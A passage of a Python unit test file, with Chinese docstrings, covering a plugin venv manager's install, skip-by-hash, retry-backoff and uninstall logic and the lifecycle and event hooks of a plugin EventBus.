        ok, msg = self.mgr.create_venv('/tmp/plugin')
        self.assertFalse(ok)
        self.assertIn('超时', msg)

    @patch('subprocess.run', side_effect=Exception('unexpected'))
    @patch('os.path.isfile', return_value=False)
    def test_create_venv_exception(self, mock_isfile, mock_run):
        """venv 创建异常应返回 False。"""
        ok, msg = self.mgr.create_venv('/tmp/plugin')
        self.assertFalse(ok)

    @patch('os.path.isfile', return_value=False)
    def test_install_requirements_no_file(self, mock_isfile):
        """无 requirements 文件时应直接成功。"""
        ok, msg = self.mgr.install_requirements('/tmp/plugin')
        self.assertTrue(ok)

    @patch('subprocess.run')
    @patch('os.path.isfile', return_value=True)
    def test_install_requirements_success(self, mock_isfile, mock_run):
        """安装依赖成功应写入元数据。"""
        mock_run.return_value = MagicMock(returncode=0, stdout='ok', stderr='')
        with patch.object(self.mgr, 'has_venv', return_value=True), \
             patch.object(self.mgr, 'validate_requirements', return_value=(True, 'ok')), \
             patch.object(self.mgr, '_requirements_hash', return_value='abc123'), \
             patch.object(self.mgr, '_read_metadata', return_value={}), \
             patch.object(self.mgr, '_write_metadata') as mock_write_metadata, \
             patch.object(self.mgr, '_parse_requirements', return_value=['requests']):
            ok, msg = self.mgr.install_requirements('/tmp/plugin')
            self.assertTrue(ok)
            mock_write_metadata.assert_called_once_with(
                '/tmp/plugin',
                {'installed_packages': ['requests'], 'requirements_hash': 'abc123'},
            )

    @patch('subprocess.run')
    @patch('os.path.isfile', return_value=True)
    def test_install_requirements_skips_when_hash_matches(self, mock_isfile, mock_run):
        """哈希一致且 venv 已满足时应跳过安装。"""
        with patch.object(self.mgr, 'has_venv', return_value=True), \
             patch.object(self.mgr, 'validate_requirements', return_value=(True, 'ok')), \
             patch.object(self.mgr, '_requirements_hash', return_value='abc123'), \
             patch.object(self.mgr, '_parse_requirements', return_value=['requests']), \
             patch.object(self.mgr, '_requirements_satisfied_in_venv', return_value=True), \
             patch.object(self.mgr, '_read_metadata', return_value={
                 'installed_packages': ['requests'],
                 'requirements_hash': 'abc123',
             }), \
             patch.object(self.mgr, '_write_metadata') as mock_write_metadata:
            ok, msg = self.mgr.install_requirements('/tmp/plugin')

        self.assertTrue(ok)
        self.assertIn('跳过安装', msg)
        mock_run.assert_not_called()
        mock_write_metadata.assert_not_called()

    def test_install_requirements_reinstalls_when_metadata_is_stale(self) -> None:
        """虚拟环境缺少真实发行包时不得仅凭旧元数据跳过安装。"""
        with tempfile.TemporaryDirectory() as plugin_dir:
            requirements_path = os.path.join(plugin_dir, 'requirements.txt')
            with open(requirements_path, 'w', encoding='utf-8') as requirements_file:
                requirements_file.write('optuna>=4.0,<5\n')
            self.enterContext(self.settings(DATA_DIR=self.enterContext(tempfile.TemporaryDirectory())))
            os.makedirs(os.path.join(self.mgr.get_venv_dir(plugin_dir), 'bin'))
            os.makedirs(self.mgr.site_packages_dir(plugin_dir))
            with open(os.path.join(self.mgr.get_venv_dir(plugin_dir), 'bin', 'python'), 'w', encoding='utf-8'):
                pass
            with open(self.mgr._metadata_path(plugin_dir), 'w', encoding='utf-8') as metadata_file:
                json.dump({
                    'installed_packages': ['optuna'],
                    'requirements_hash': self.mgr._requirements_hash(requirements_path),
                }, metadata_file)

            with patch('subprocess.run') as mock_run:
                mock_run.return_value = MagicMock(returncode=0, stdout='installed', stderr='')
                ok, message = self.mgr.install_requirements(plugin_dir)

        self.assertTrue(ok)
        self.assertIn('installed', message)
        mock_run.assert_called_once()

    @patch('subprocess.run')
    @patch('os.path.isfile', return_value=True)
    def test_install_requirements_records_hash_when_metadata_satisfies(self, mock_isfile, mock_run):
        """元数据满足但缺哈希时应补记哈希。"""
        with patch.object(self.mgr, 'has_venv', return_value=True), \
             patch.object(self.mgr, 'validate_requirements', return_value=(True, 'ok')), \
             patch.object(self.mgr, '_requirements_hash', return_value='abc123'), \
             patch.object(self.mgr, '_parse_requirements', return_value=['requests']), \
             patch.object(self.mgr, '_requirements_satisfied_in_venv', return_value=True), \
             patch.object(self.mgr, '_read_metadata', return_value={'installed_packages': ['requests']}), \
             patch.object(self.mgr, '_write_metadata') as mock_write_metadata:
            ok, msg = self.mgr.install_requirements('/tmp/plugin')

        self.assertTrue(ok)
        self.assertIn('跳过安装', msg)
        mock_run.assert_not_called()
        mock_write_metadata.assert_called_once_with(
            '/tmp/plugin',
            {'installed_packages': ['requests'], 'requirements_hash': 'abc123'},
        )

    @patch('subprocess.run')
    @patch('os.path.isfile', return_value=True)
    def test_install_requirements_skips_empty_requirements(self, mock_isfile, mock_run):
        """空依赖列表应跳过安装并记录空清单。"""
        with patch.object(self.mgr, 'has_venv', return_value=True), \
             patch.object(self.mgr, 'validate_requirements', return_value=(True, 'ok')), \
             patch.object(self.mgr, '_requirements_hash', return_value='abc123'), \
             patch.object(self.mgr, '_parse_requirements', return_value=[]), \
             patch.object(self.mgr, '_read_metadata', return_value={}), \
             patch.object(self.mgr, '_write_metadata') as mock_write_metadata:
            ok, msg = self.mgr.install_requirements('/tmp/plugin')

        self.assertTrue(ok)
        self.assertIn('跳过安装', msg)
        mock_run.assert_not_called()
        mock_write_metadata.assert_called_once_with(
            '/tmp/plugin',
            {'installed_packages': [], 'requirements_hash': 'abc123'},
        )

    @patch('subprocess.run')
    @patch('os.path.isfile', return_value=True)
    def test_install_requirements_failure(self, mock_isfile, mock_run):
        """依赖安装失败应返回 False。"""
        mock_run.return_value = MagicMock(returncode=1, stdout='', stderr='error')
        with patch.object(self.mgr, 'has_venv', return_value=True), \
             patch.object(self.mgr, 'validate_requirements', return_value=(True, 'ok')), \
             patch.object(self.mgr, '_requirements_hash', return_value='abc123'), \
             patch.object(self.mgr, '_parse_requirements', return_value=['requests']), \
             patch.object(self.mgr, '_read_metadata', return_value={}), \
             patch.object(self.mgr, '_write_metadata'):
            ok, msg = self.mgr.install_requirements('/tmp/plugin')
            self.assertFalse(ok)

    @patch('subprocess.run')
    @patch('os.path.isfile', return_value=True)
    def test_install_requirements_timeout(self, mock_isfile, mock_run):
        """依赖安装超时应失败并提示超时。"""
        mock_run.side_effect = subprocess.TimeoutExpired(cmd='pip', timeout=600)
        with patch.object(self.mgr, 'has_venv', return_value=True), \
             patch.object(self.mgr, 'validate_requirements', return_value=(True, 'ok')), \
             patch.object(self.mgr, '_requirements_hash', return_value='abc123'), \
             patch.object(self.mgr, '_parse_requirements', return_value=['requests']), \
             patch.object(self.mgr, '_read_metadata', return_value={}), \
             patch.object(self.mgr, '_write_metadata'):
            ok, msg = self.mgr.install_requirements('/tmp/plugin')
            self.assertFalse(ok)
            self.assertIn('超时', msg)

    @patch('src.apps.plugin.core.venv_manager.time.time', return_value=100)
    @patch('subprocess.run')
    @patch('os.path.isfile', return_value=True)
    def test_install_requirements_respects_recent_failure_for_same_hash(self, mock_isfile, mock_run, mock_time):
        """同一哈希刚失败过时应遵守退避不重试。"""
        with patch.object(self.mgr, 'has_venv', return_value=True), \
             patch.object(self.mgr, 'validate_requirements', return_value=(True, 'ok')), \
             patch.object(self.mgr, '_requirements_hash', return_value='same-hash'), \
             patch.object(self.mgr, '_parse_requirements', return_value=['requests']), \
             patch.object(self.mgr, '_requirements_satisfied_in_venv', return_value=False), \
             patch.object(self.mgr, '_read_metadata', return_value={
                 'install_retry': {'requirements_hash': 'same-hash', 'after': 120},
             }):
            ok, msg = self.mgr.install_requirements('/tmp/plugin')
        self.assertFalse(ok)
        self.assertIn('刚刚失败', msg)
        mock_run.assert_not_called()

    @patch('subprocess.run')
    def test_install_package_success(self, mock_run):
        """安装单个包成功应返回 True。"""
        mock_run.return_value = MagicMock(returncode=0, stdout='ok', stderr='')
        with patch.object(self.mgr, 'has_venv', return_value=True), \
             patch.object(self.mgr, '_read_metadata', return_value={}), \
             patch.object(self.mgr, '_write_metadata'):
            ok, msg = self.mgr.install_package('/tmp/plugin', 'requests')
            self.assertTrue(ok)

    @patch('subprocess.run')
    def test_install_package_failure(self, mock_run):
        """安装单个包失败应返回 False。"""
        mock_run.return_value = MagicMock(returncode=1, stdout='', stderr='error')
        with patch.object(self.mgr, 'has_venv', return_value=True):
            ok, msg = self.mgr.install_package('/tmp/plugin', 'requests')
            self.assertFalse(ok)

    @patch('subprocess.run')
    def test_install_package_timeout(self, mock_run):
        """安装单个包超时应返回 False。"""
        mock_run.side_effect = subprocess.TimeoutExpired(cmd='pip', timeout=300)
        with patch.object(self.mgr, 'has_venv', return_value=True):
            ok, msg = self.mgr.install_package('/tmp/plugin', 'requests')
            self.assertFalse(ok)

    @patch('subprocess.run')
    def test_install_package_creates_venv_if_needed(self, mock_run):
        """venv 不存在时应先创建再安装。"""
        mock_run.return_value = MagicMock(returncode=0, stdout='ok', stderr='')
        with patch.object(self.mgr, 'has_venv', side_effect=[False, True]), \
             patch.object(self.mgr, 'create_venv', return_value=(True, '')), \
             patch.object(self.mgr, '_read_metadata', return_value={}), \
             patch.object(self.mgr, '_write_metadata'):
            ok, msg = self.mgr.install_package('/tmp/plugin', 'requests')
            self.assertTrue(ok)

    def test_uninstall_package_no_venv(self):
        """venv 不存在时卸载应返回 False。"""
        with patch.object(self.mgr, 'has_venv', return_value=False):
            ok, msg = self.mgr.uninstall_package('/tmp/plugin', 'requests')
            self.assertFalse(ok)

    @patch('subprocess.run')
    def test_uninstall_package_success(self, mock_run):
        """卸载包成功应返回 True。"""
        mock_run.return_value = MagicMock(returncode=0, stdout='', stderr='')
        with patch.object(self.mgr, 'has_venv', return_value=True), \
             patch.object(self.mgr, '_read_metadata', return_value={'installed_packages': ['requests']}), \
             patch.object(self.mgr, '_write_metadata'):
            ok, msg = self.mgr.uninstall_package('/tmp/plugin', 'requests')
            self.assertTrue(ok)

    @patch('subprocess.run', side_effect=Exception('fail'))
    def test_uninstall_package_exception(self, mock_run):
        """卸载异常应返回 False。"""
        with patch.object(self.mgr, 'has_venv', return_value=True), \
             patch.object(self.mgr, '_read_metadata', return_value={}):
            ok, msg = self.mgr.uninstall_package('/tmp/plugin', 'requests')
            self.assertFalse(ok)

    def test_list_installed_packages_no_venv(self):
        """venv 不存在时应返回空列表。"""
        with patch.object(self.mgr, 'has_venv', return_value=False):
            result = self.mgr.list_installed_packages('/tmp/plugin')
            self.assertEqual(result, [])

    @patch('subprocess.run')
    def test_list_installed_packages_success(self, mock_run):
        """应正确解析已安装包列表。"""
        mock_run.return_value = MagicMock(
            returncode=0,
            stdout=json.dumps([{'name': 'requests', 'version': '2.28.0'}]),
            stderr=''
        )
        with patch.object(self.mgr, 'has_venv', return_value=True):
            result = self.mgr.list_installed_packages('/tmp/plugin')
            self.assertEqual(len(result), 1)
            self.assertEqual(result[0]['name'], 'requests')

    @patch('subprocess.run')
    def test_list_installed_packages_failure(self, mock_run):
        """查询失败应返回空列表。"""
        mock_run.return_value = MagicMock(returncode=1, stdout='', stderr='error')
        with patch.object(self.mgr, 'has_venv', return_value=True):
            result = self.mgr.list_installed_packages('/tmp/plugin')
            self.assertEqual(result, [])

    @patch('subprocess.run', side_effect=Exception('fail'))
    def test_list_installed_packages_exception(self, mock_run):
        """查询异常应返回空列表。"""
        with patch.object(self.mgr, 'has_venv', return_value=True):
            result = self.mgr.list_installed_packages('/tmp/plugin')
            self.assertEqual(result, [])

    def test_add_to_path(self):
        """add_to_path 应把插件 site-packages 加入 sys.path。"""
        site_pkg = self.mgr.site_packages_dir('/tmp/plugin')
        with patch('os.path.isdir', return_value=True):
            self.mgr.add_to_path('p1', '/tmp/plugin')
            self.assertIn(site_pkg, sys.path)
            self.mgr.remove_from_path('p1', '/tmp/plugin')

    def test_remove_from_path(self):
        """remove_from_path 应移除插件路径记录。"""
        with patch('os.path.isdir', return_value=True):
            self.mgr.add_to_path('p1', '/tmp/plugin')
            self.mgr.remove_from_path('p1', '/tmp/plugin')
            self.assertNotIn('p1', self.mgr._plugin_paths)

    def test_destroy_venv(self):
        """destroy_venv 应删除 venv 目录。"""
        with patch('os.path.isdir', return_value=True), \
             patch('shutil.rmtree') as mock_rmtree:
            self.mgr.destroy_venv('/tmp/plugin')
            mock_rmtree.assert_called_once()

    def test_destroy_venv_not_exists(self):
        """venv 不存在时销毁不应报错。"""
        with patch('os.path.isdir', return_value=False):
            self.mgr.destroy_venv('/tmp/plugin')

    def test_read_metadata_no_file(self):
        """无元数据文件时应返回默认结构。"""
        with patch('os.path.isfile', return_value=False):
            result = self.mgr._read_metadata('/tmp/plugin')
            self.assertEqual(result, {'installed_packages': []})

    def test_read_metadata_with_file(self):
        """应正确读取元数据文件。"""
        from io import StringIO

        metadata = {'installed_packages': ['requests']}
        with patch('os.path.isfile', return_value=True), \
             patch('builtins.open', MagicMock(return_value=StringIO(json.dumps(metadata)))), \
             patch('json.load', return_value=metadata):
            result = self.mgr._read_metadata('/tmp/plugin')
            self.assertEqual(result['installed_packages'], ['requests'])

    def test_read_metadata_corrupted(self):
        """元数据损坏时应返回默认结构。"""
        with patch('os.path.isfile', return_value=True), \
             patch('builtins.open', MagicMock(side_effect=Exception('corrupt'))):
            result = self.mgr._read_metadata('/tmp/plugin')
            self.assertEqual(result, {'installed_packages': []})

    def test_parse_requirements(self):
        """_parse_requirements 应解析包名并忽略注释与空行。"""
        from io import StringIO

        content = "requests>=2.0\nurllib3==1.26\n# comment\n\nflask~=2.0"
        with patch('builtins.open', MagicMock(return_value=StringIO(content))):
            result = self.mgr._parse_requirements('/tmp/requirements.txt')
            self.assertEqual(result, ['requests', 'urllib3', 'flask'])

    def test_parse_requirements_empty(self):
        """文件不存在时应返回空列表。"""
        with patch('builtins.open', MagicMock(side_effect=Exception('no file'))):
            result = self.mgr._parse_requirements('/tmp/requirements.txt')
            self.assertEqual(result, [])


class ConcretePlugin(BasePlugin):
    """用于测试的具体插件实现"""
    plugin_id = 'test-concrete'
    plugin_name = 'Test Concrete Plugin'

    def __init__(self):
        """初始化 Hook 调用记录。"""
        self.hook_calls = []

    def on_load(self):
        """加载 Hook：记录调用。"""
        self.hook_calls.append('on_load')

    def on_unload(self):
        """卸载 Hook：记录调用。"""
        self.hook_calls.append('on_unload')

    def on_enable(self):
        """启用 Hook：记录调用。"""
        self.hook_calls.append('on_enable')

    def on_disable(self):
        """禁用 Hook：记录调用。"""
        self.hook_calls.append('on_disable')

    def on_node_online(self, event):
        """节点上线 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_node_online', event.data))

    def on_node_offline(self, event):
        """节点下线 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_node_offline', event.data))

    def on_node_alarm(self, event):
        """节点告警 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_node_alarm', event.data))

    def on_node_alarm_resolved(self, event):
        """节点告警恢复 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_node_alarm_resolved', event.data))

    def on_node_info_updated(self, event):
        """节点信息更新 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_node_info_updated', event.data))

    def on_node_usage_updated(self, event):
        """节点用量更新 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_node_usage_updated', event.data))

    def on_user_login(self, event):
        """用户登录 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_user_login', event.data))

    def on_user_logout(self, event):
        """用户登出 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_user_logout', event.data))

    def on_setting_changed(self, event):
        """设置变更 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_setting_changed', event.data))

    def on_plugin_loaded(self, event):
        """插件加载 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_plugin_loaded', event.data))

    def on_plugin_unloaded(self, event):
        """插件卸载 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_plugin_unloaded', event.data))

    def on_group_created(self, event):
        """集群创建 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_group_created', event.data))

    def on_group_updated(self, event):
        """集群更新 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_group_updated', event.data))

    def on_group_deleted(self, event):
        """集群删除 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_group_deleted', event.data))

    def on_command_start(self, event):
        """命令开始 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_command_start', event.data))

    def on_command_output(self, event):
        """命令输出 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_command_output', event.data))

    def on_command_complete(self, event):
        """命令完成 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_command_complete', event.data))

    def on_file_distribution_created(self, event):
        """文件分发创建 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_file_distribution_created', event.data))

    def on_file_download_success(self, event):
        """文件下载成功 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_file_download_success', event.data))

    def on_file_download_failure(self, event):
        """文件下载失败 Hook：记录调用与事件数据。"""
        self.hook_calls.append(('on_file_download_failure', event.data))


class PluginWithoutHooks(BasePlugin):
    """没有重写任何 Hook 的插件"""
    plugin_id = 'no-hooks'
    plugin_name = 'No Hooks Plugin'

    def on_load(self):
        """基类默认加载行为：无需额外动作。"""
        pass


class PluginHookLifecycleTests(BaseTestCase):
    """测试生命周期 Hook: on_load, on_unload, on_enable, on_disable"""

    def setUp(self):
        """构造 test-concrete 插件实例与上下文。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()
        self.ctx = PluginContext(
            plugin_id='test-concrete',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['*'],
            plugin_dir='/tmp/test',
        )
        self.plugin = ConcretePlugin()
        self.plugin.set_context(self.ctx)

    def test_on_load_called(self):
        """on_load 应记录调用。"""
        self.plugin.on_load()
        self.assertIn('on_load', self.plugin.hook_calls)

    def test_on_unload_called(self):
        """on_unload 应记录调用。"""
        self.plugin.on_unload()
        self.assertIn('on_unload', self.plugin.hook_calls)

    def test_on_enable_called(self):
        """on_enable 应记录调用。"""
        self.plugin.on_enable()
        self.assertIn('on_enable', self.plugin.hook_calls)

    def test_on_disable_called(self):
        """on_disable 应记录调用。"""
        self.plugin.on_disable()
        self.assertIn('on_disable', self.plugin.hook_calls)

    def test_lifecycle_order(self):
        """生命周期 Hook 应按加载、启用、禁用、卸载顺序记录。"""
        self.plugin.on_load()
        self.plugin.on_enable()
        self.plugin.on_disable()
        self.plugin.on_unload()
        self.assertEqual(self.plugin.hook_calls, ['on_load', 'on_enable', 'on_disable', 'on_unload'])


class PluginHookNodeEventTests(BaseTestCase):
    """测试节点事件 Hook: on_node_online, on_node_offline, on_node_alarm 等"""

    def setUp(self):
        """构造 test-concrete 插件实例与上下文。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()
        self.ctx = PluginContext(
            plugin_id='test-concrete',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['*'],
            plugin_dir='/tmp/test',
        )
        self.plugin = ConcretePlugin()
        self.plugin.set_context(self.ctx)

    def test_on_node_online(self):
        """节点上线事件应正确记录。"""
        data = {'uuid': 'node-1', 'name': 'test-node'}
        self.plugin.on_node_online(Event('node.online', data))
        self.assertEqual(self.plugin.hook_calls, [('on_node_online', data)])

    def test_on_node_offline(self):
        """节点下线事件应正确记录。"""
        data = {'uuid': 'node-1', 'name': 'test-node'}
        self.plugin.on_node_offline(Event('node.offline', data))
        self.assertEqual(self.plugin.hook_calls, [('on_node_offline', data)])

    def test_on_node_alarm(self):
        """节点告警事件应正确记录。"""
        data = {'uuid': 'node-1', 'module': 'CPU', 'threshold': 90, 'current': 95}
        self.plugin.on_node_alarm(Event('node.alarm', data))
        self.assertEqual(self.plugin.hook_calls, [('on_node_alarm', data)])

    def test_on_node_alarm_resolved(self):
        """节点告警恢复事件应正确记录。"""
        data = {'uuid': 'node-1', 'module': 'CPU'}
        self.plugin.on_node_alarm_resolved(Event('node.alarm_resolved', data))
        self.assertEqual(self.plugin.hook_calls, [('on_node_alarm_resolved', data)])

    def test_on_node_info_updated(self):
        """节点信息更新事件应正确记录。"""
        data = {'uuid': 'node-1', 'hostname': 'new-hostname'}
        self.plugin.on_node_info_updated(Event('node.info_updated', data))
        self.assertEqual(self.plugin.hook_calls, [('on_node_info_updated', data)])

    def test_on_node_usage_updated(self):
        """节点用量更新事件应正确记录。"""
        data = {'uuid': 'node-1', 'cpu': 50, 'memory': 60}
        self.plugin.on_node_usage_updated(Event('node.usage_updated', data))
        self.assertEqual(self.plugin.hook_calls, [('on_node_usage_updated', data)])

    def test_multiple_node_events(self):
        """多个节点事件应依次记录。"""
        self.plugin.on_node_online(Event('node.online', {'uuid': '1'}))
        self.plugin.on_node_alarm(Event('node.alarm', {'uuid': '1'}))
        self.plugin.on_node_alarm_resolved(Event('node.alarm_resolved', {'uuid': '1'}))
        self.plugin.on_node_offline(Event('node.offline', {'uuid': '1'}))
        self.assertEqual(len(self.plugin.hook_calls), 4)


class PluginHookUserEventTests(BaseTestCase):
    """测试用户事件 Hook: on_user_login, on_user_logout"""

    def setUp(self):
        """构造 test-concrete 插件实例与上下文。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()
        self.ctx = PluginContext(
            plugin_id='test-concrete',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['*'],
            plugin_dir='/tmp/test',
        )
        self.plugin = ConcretePlugin()
        self.plugin.set_context(self.ctx)

    def test_on_user_login(self):
        """用户登录事件应正确记录。"""
        data = {'user_id': 1, 'username': 'admin', 'ip': '127.0.0.1'}
        self.plugin.on_user_login(Event('user.login', data))
        self.assertEqual(self.plugin.hook_calls, [('on_user_login', data)])

    def test_on_user_logout(self):
        """用户登出事件应正确记录。"""
        data = {'user_id': 1, 'username': 'admin'}
        self.plugin.on_user_logout(Event('user.logout', data))
        self.assertEqual(self.plugin.hook_calls, [('on_user_logout', data)])


class PluginHookSystemEventTests(BaseTestCase):
    """测试系统事件 Hook: on_setting_changed, on_plugin_loaded/unloaded"""

    def setUp(self):
        """构造 test-concrete 插件实例与上下文。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()
        self.ctx = PluginContext(
            plugin_id='test-concrete',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['*'],
            plugin_dir='/tmp/test',
        )
        self.plugin = ConcretePlugin()
        self.plugin.set_context(self.ctx)

    def test_on_setting_changed(self):
        """设置变更事件应正确记录。"""
        data = {'key': 'base.website_name', 'old': 'old', 'new': 'new'}
        self.plugin.on_setting_changed(Event('system.setting_changed', data))
        self.assertEqual(self.plugin.hook_calls, [('on_setting_changed', data)])

    def test_on_plugin_loaded(self):
        """插件加载事件应正确记录。"""
        data = {'plugin_id': 'other-plugin', 'version': '1.0.0'}
        self.plugin.on_plugin_loaded(Event('system.plugin_loaded', data))
        self.assertEqual(self.plugin.hook_calls, [('on_plugin_loaded', data)])

    def test_on_plugin_unloaded(self):
        """插件卸载事件应正确记录。"""
        data = {'plugin_id': 'other-plugin'}
        self.plugin.on_plugin_unloaded(Event('system.plugin_unloaded', data))
        self.assertEqual(self.plugin.hook_calls, [('on_plugin_unloaded', data)])


class PluginHookGroupEventTests(BaseTestCase):
    """测试集群事件 Hook: on_group_created, on_group_updated, on_group_deleted"""

    def setUp(self):
        """构造 test-concrete 插件实例与上下文。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()
        self.ctx = PluginContext(
            plugin_id='test-concrete',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['*'],
            plugin_dir='/tmp/test',
        )
        self.plugin = ConcretePlugin()
        self.plugin.set_context(self.ctx)

    def test_on_group_created(self):
        """集群创建事件应正确记录。"""
        data = {'group_id': 1, 'name': 'prod', 'leader': 1, 'nodes': ['n1', 'n2']}
        self.plugin.on_group_created(Event('group.created', data))
        self.assertEqual(self.plugin.hook_calls, [('on_group_created', data)])

    def test_on_group_updated(self):
        """集群更新事件应正确记录。"""
        data = {'group_id': 1, 'changes': {'name': 'staging'}}
        self.plugin.on_group_updated(Event('group.updated', data))
        self.assertEqual(self.plugin.hook_calls, [('on_group_updated', data)])

    def test_on_group_deleted(self):
        """集群删除事件应正确记录。"""
        data = {'group_id': 1, 'name': 'old-group'}
        self.plugin.on_group_deleted(Event('group.deleted', data))
        self.assertEqual(self.plugin.hook_calls, [('group_deleted', data)] if False else [('on_group_deleted', data)])


class PluginHookCommandEventTests(BaseTestCase):
    """测试命令事件 Hook: on_command_start, on_command_output, on_command_complete"""

    def setUp(self):
        """构造 test-concrete 插件实例与上下文。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()
        self.ctx = PluginContext(
            plugin_id='test-concrete',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['*'],
            plugin_dir='/tmp/test',
        )
        self.plugin = ConcretePlugin()
        self.plugin.set_context(self.ctx)

    def test_on_command_start(self):
        """命令开始事件应正确记录。"""
        data = {'task_uuid': 't1', 'group_id': 1, 'shell': 'ls -la', 'user': 1}
        self.plugin.on_command_start(Event('command.executed', data))
        self.assertEqual(self.plugin.hook_calls, [('on_command_start', data)])

    def test_on_command_output(self):
        """命令输出事件应正确记录。"""
        data = {'task_uuid': 't1', 'node_uuid': 'n1', 'line': 'file.txt'}
        self.plugin.on_command_output(Event('command.output', data))
        self.assertEqual(self.plugin.hook_calls, [('on_command_output', data)])

    def test_on_command_complete(self):
        """命令完成事件应正确记录。"""
        data = {'task_uuid': 't1', 'node_uuid': 'n1', 'code': 0, 'error': ''}
        # 命令完成结果事件宿主发布名是 command.completed（经域事件桥接）。
        # 历史名 command.complete 已废弃：无宿主发布方、不在内置契约内。
        self.plugin.on_command_complete(Event('command.completed', data))
        self.assertEqual(self.plugin.hook_calls, [('on_command_complete', data)])


class PluginHookFileEventTests(BaseTestCase):
    """测试文件分发事件 Hook: on_file_distribution_created, on_file_download_success/failure"""

    def setUp(self):
        """构造 test-concrete 插件实例与上下文。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()
        self.ctx = PluginContext(
            plugin_id='test-concrete',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['*'],
            plugin_dir='/tmp/test',
        )
        self.plugin = ConcretePlugin()
        self.plugin.set_context(self.ctx)

    def test_on_file_distribution_created(self):
        """文件分发创建事件应正确记录。"""
        data = {'task_uuid': 't1', 'group_id': 1, 'files': ['f1.txt']}
        self.plugin.on_file_distribution_created(Event('file_distribution.created', data))
        self.assertEqual(self.plugin.hook_calls, [('on_file_distribution_created', data)])

    def test_on_file_download_success(self):
        """文件下载成功事件应正确记录。"""
        data = {'task_uuid': 't1', 'node_uuid': 'n1', 'file': 'f1.txt'}
        self.plugin.on_file_download_success(Event('file.download_success', data))
        self.assertEqual(self.plugin.hook_calls, [('on_file_download_success', data)])

    def test_on_file_download_failure(self):
        """文件下载失败事件应正确记录。"""
        data = {'task_uuid': 't1', 'node_uuid': 'n1', 'file': 'f1.txt', 'error': 'timeout'}
        self.plugin.on_file_download_failure(Event('file.download_failure', data))
        self.assertEqual(self.plugin.hook_calls, [('on_file_download_failure', data)])


class EventBusHookSubscriptionTests(BaseTestCase):
    """测试 EventBus 对所有 Hook 事件的订阅和发布"""

    def setUp(self):
        """构造事件总线与接收记录。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.received = []

    def _handler(self, event):
        """记录事件名与数据的订阅处理器。"""
        self.received.append((event.name, event.data))

    def test_subscribe_and_publish_node_online(self):
        """订阅后发布节点上线事件应被收到。"""
        self.bus.subscribe('node.online', 'p1', self._handler)
        self.bus.publish_sync('node.online', {'uuid': 'n1'})
        self.assertEqual(len(self.received), 1)
        self.assertEqual(self.received[0][0], 'node.online')

    def test_subscribe_and_publish_node_offline(self):
        """订阅后发布节点下线事件应被收到。"""
        self.bus.subscribe('node.offline', 'p1', self._handler)
        self.bus.publish_sync('node.offline', {'uuid': 'n1'})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_node_alarm(self):
        """订阅后发布节点告警事件应被收到。"""
        self.bus.subscribe('node.alarm', 'p1', self._handler)
        self.bus.publish_sync('node.alarm', {'uuid': 'n1', 'module': 'CPU'})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_group_created(self):
        """订阅后发布集群创建事件应被收到。"""
        self.bus.subscribe('group.created', 'p1', self._handler)
        self.bus.publish_sync('group.created', {'group_id': 1, 'name': 'prod'})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_group_updated(self):
        """订阅后发布集群更新事件应被收到。"""
        self.bus.subscribe('group.updated', 'p1', self._handler)
        self.bus.publish_sync('group.updated', {'group_id': 1, 'changes': {}})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_group_deleted(self):
        """订阅后发布集群删除事件应被收到。"""
        self.bus.subscribe('group.deleted', 'p1', self._handler)
        self.bus.publish_sync('group.deleted', {'group_id': 1})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_command_start(self):
        """订阅后发布命令执行事件应被收到。"""
        self.bus.subscribe('command.executed', 'p1', self._handler)
        self.bus.publish_sync('command.executed', {'task_uuid': 't1', 'shell': 'ls'})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_command_output(self):
        """订阅后发布命令输出事件应被收到。"""
        self.bus.subscribe('command.output', 'p1', self._handler)
        self.bus.publish_sync('command.output', {'task_uuid': 't1', 'line': 'data'})
        self.assertEqual(len(self.received), 1)

    def test_subscribe_and_publish_command_complete(self):
        """订阅后发布命令完成事件应被收到。"""
        # 用宿主要发布的命令完成事件名（command.completed），不用已废弃的
        # 历史别名 command.complete（已移出内置事件契约）。
        self.bus.subscribe('command.completed', 'p1', self._handler)
        self.bus.publish_sync('command.completed', {'task_uuid': 't1', 'code': 0})
        self.assertEqual(len(self.received), 1)

